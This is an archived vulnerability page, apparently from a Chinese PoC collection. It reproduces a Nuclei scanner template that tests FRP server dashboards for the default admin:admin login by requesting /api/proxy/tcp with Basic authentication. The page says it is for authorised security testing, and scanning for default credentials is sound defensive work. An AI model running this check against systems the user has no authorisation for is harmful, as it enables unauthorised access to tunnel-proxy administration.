---
title: 'frp-default-login: FRP Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: FRP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/frps/frp-default-login.yaml
biupoc_url: https://poc.biu.life/ti/u8exX3zGan0lpmk42ULXDSpI808SW0E8ai92hPocAASQ3t4MAzXQtOjdjmGzdqSM-xl5wIk
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/frp-default-login.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/fatedier/frp
- http://frp.info/doc20.html
- https://gofrp.org/en/docs/features/common/authentication/
---

# frp-default-login: FRP Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u8exX3zGan0lpmk42ULXDSpI808SW0E8ai92hPocAASQ3t4MAzXQtOjdjmGzdqSM-xl5wIk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：FRP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FRP default login credentials were discovered.

## PoC

```yaml
id: frp-default-login

info:
  name: FRP Default Login
  author: pikpikcu
  severity: high
  description: FRP default login credentials were discovered.
  reference:
    - https://github.com/fatedier/frp/issues/1840
  classification:
    cwe-id: CWE-798
  metadata:
    max-request: 1
  tags: frp,default-login,vuln

http:
  - raw:
      - |
        GET /api/proxy/tcp HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"proxies":'
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100aabad20190aacd067db445b781de3f67d01a9fb75e8b7c2a3a7d4d5bdbb5436a022100fb21c078d6d9db5c822adea48db9f7188f4e505c677c805f2f8807328d5519b7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_frp-default-login-frp-default-login.yaml`](../../pocs/2025/2025_frp-default-login-frp-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/frps/frp-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/frp-default-login.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/fatedier/frp
- http://frp.info/doc20.html
- https://gofrp.org/en/docs/features/common/authentication/
